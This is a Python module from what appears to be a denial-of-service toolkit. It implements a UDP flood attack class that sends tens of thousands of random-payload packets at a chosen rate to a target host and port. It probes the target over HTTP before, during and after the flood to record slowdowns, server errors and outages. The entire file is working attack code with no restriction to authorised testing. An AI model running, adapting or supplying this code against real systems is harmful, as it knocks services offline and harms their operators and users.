#!/usr/bin/env python3
"""
UDP Flood Attack Module
Sends UDP packets to overwhelm the target
"""

import time
import random
import socket
import struct
from typing import Dict, Any
import threading

try:
    import requests
    REQUESTS_AVAILABLE = True
except Exception:
    REQUESTS_AVAILABLE = False
from .base_attack import BaseAttack

class UDPFloodAttack(BaseAttack):
    """UDP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.source_ports = list(range(1024, 65535))
    
    def get_name(self) -> str:
        return "UDP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends UDP packets to overwhelm the target with traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'packet_count': {
                'type': 'int',
                'default': 10000,
                'min': 1000,
                'max': 100000,
                'description': 'Number of UDP packets to send'
            },
            'packet_rate': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Packets per second'
            },
            'payload_size': {
                'type': 'int',
                'default': 1024,
                'min': 0,
                'max': 1400,
                'description': 'Payload size in bytes'
            }
        }
    
    def _execute_attack(self) -> None:
        """Execute UDP flood attack with proper packet verification"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 1024)
            duration = self.params.get('duration', 0)

            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate > 0 else 0.001
            stop_time = time.time() + duration if duration and duration > 0 else None

            # Prepare validation storage
            if 'validation' not in self.stats:
                self.stats['validation'] = {'http': {'pre': None, 'during': [], 'post': None}}

            # Create UDP socket with proper configuration
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

            # Set socket options for better performance
            try:
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            except:
                pass  # Some systems don't support all options

            # Pre-attack HTTP probe (best-effort)
            self._http_probe(stage='pre')

            # Background during-attack probe every 5s
            stop_monitor = threading.Event()
            monitor_thread = threading.Thread(target=self._http_probe_monitor, args=(stop_monitor,), daemon=True)
            monitor_thread.start()

            print(f"🎯 Starting UDP flood attack on {self.target['host']}:{self.target['port']}")
            print(f"📊 Parameters: {packet_count} packets, {packet_rate} pps, {payload_size} bytes")

            packets_sent = 0
            packets_failed = 0

            try:
                # Create and send packets with verification
                for i in range(packet_count):
                    if not self.is_running:
                        break
                    if stop_time and time.time() >= stop_time:
                        break

                    # Generate payload
                    payload = self._generate_payload(payload_size)

                    # Clean target host
                    target_host = self._extract_host_from_target(self.target.get('host', ''))
                    target_port = int(self.target.get('port', 80))

                    # Send packet and verify
                    try:
                        # Send packet
                        bytes_sent = sock.sendto(payload, (target_host, target_port))

                        # Verify packet was sent (check if bytes_sent matches payload size)
                        if bytes_sent == len(payload):
                            packets_sent += 1
                            # Update statistics only for successfully sent packets
                            self._update_stats(packets=1, bytes=bytes_sent, requests=1, successful_requests=1)
                            print(f"✅ Packet {i+1}/{packet_count} sent successfully ({bytes_sent} bytes)")
                        else:
                            packets_failed += 1
                            self._add_error(f"Packet {i+1}: Sent {bytes_sent} bytes, expected {len(payload)}")
                            self._update_stats(packets=1, bytes=bytes_sent, requests=1, successful_requests=0)

                    except Exception as send_err:
                        packets_failed += 1
                        self._add_error(f"Failed to send packet {i+1}: {str(send_err)}")
                        self._update_stats(packets=1, bytes=0, requests=1, successful_requests=0)

                    # Add delay between packets
                    if delay > 0:
                        time.sleep(delay)

                    # Progress update every 100 packets
                    if (i + 1) % 100 == 0:
                        success_rate = (packets_sent / (packets_sent + packets_failed)) * 100 if (packets_sent + packets_failed) > 0 else 0
                        print(f"📊 Progress: {i+1}/{packet_count} packets | Sent: {packets_sent} | Failed: {packets_failed} | Success Rate: {success_rate:.1f}%")

            finally:
                sock.close()
                # Stop monitor and do post probe
                stop_monitor.set()
                try:
                    monitor_thread.join(timeout=2)
                except Exception:
                    pass
                self._http_probe(stage='post')

                # Final summary
                total_packets = packets_sent + packets_failed
                success_rate = (packets_sent / total_packets) * 100 if total_packets > 0 else 0
                print(f"📊 Final Results: {packets_sent}/{total_packets} packets sent successfully ({success_rate:.1f}% success rate)")

        except Exception as e:
            self._add_error(f"UDP flood execution error: {str(e)}")
            print(f"❌ UDP flood execution error: {str(e)}")
    
    def _generate_payload(self, size: int) -> bytes:
        """Generate random payload data"""
        return bytes(random.getrandbits(8) for _ in range(size))

    def _extract_host_from_target(self, target_host: str) -> str:
        """Extract clean hostname from possibly full URL"""
        if target_host.startswith('http://') or target_host.startswith('https://'):
            target_host = target_host.split('://', 1)[1]
        if '/' in target_host:
            target_host = target_host.split('/', 1)[0]
        if ':' in target_host and not target_host.count(':') > 1:  # avoid IPv6 split
            target_host = target_host.split(':', 1)[0]
        return target_host

    # --- Verification helpers ---
    def _http_probe(self, stage: str) -> None:
        """Best-effort HTTP health probe to correlate visible impact."""
        if not REQUESTS_AVAILABLE:
            return
        try:
            protocol = 'https' if int(self.target.get('port', 80)) == 443 else 'http'
            host = self._extract_host_from_target(self.target.get('host', ''))
            path = self.target.get('path', '/') or '/'
            url = f"{protocol}://{host}:{self.target.get('port', 80)}{path}"

            t0 = time.time()
            resp = requests.get(url, timeout=5, allow_redirects=False, verify=False)
            rt_ms = (time.time() - t0) * 1000

            # Enhanced response analysis
            entry = {
                'status': resp.status_code,
                'rt_ms': rt_ms,
                'content_length': len(resp.content),
                'server': resp.headers.get('server', 'Unknown'),
                'content_type': resp.headers.get('content-type', 'Unknown'),
                'timestamp': time.time(),
                'stage': stage
            }

            # Analyze if this indicates UDP flood impact
            if rt_ms > 2000:  # > 2 seconds response time
                entry['impact'] = 'slow_response'
            elif resp.status_code >= 500:
                entry['impact'] = 'server_error'
            elif resp.status_code == 429:  # Rate limited
                entry['impact'] = 'rate_limited'
            else:
                entry['impact'] = 'normal'

        except requests.exceptions.Timeout:
            entry = {
                'error': 'timeout',
                'stage': stage,
                'impact': 'timeout',
                'timestamp': time.time()
            }
        except requests.exceptions.ConnectionError:
            entry = {
                'error': 'connection_error',
                'stage': stage,
                'impact': 'unreachable',
                'timestamp': time.time()
            }
        except Exception as e:
            entry = {
                'error': str(e),
                'stage': stage,
                'impact': 'error',
                'timestamp': time.time()
            }

        # store
        val = self.stats.get('validation', {}).get('http')
        if val is None:
            self.stats['validation'] = {'http': {'pre': None, 'during': [], 'post': None}}
            val = self.stats['validation']['http']
        if stage == 'pre':
            val['pre'] = entry
        elif stage == 'post':
            val['post'] = entry
        else:
            # during
            val['during'].append(entry)

    def _http_probe_monitor(self, stop_evt: threading.Event) -> None:
        """Periodically probe HTTP while the attack is running."""
        while not stop_evt.is_set() and self.is_running:
            self._http_probe(stage='during')
            stop_evt.wait(5.0)
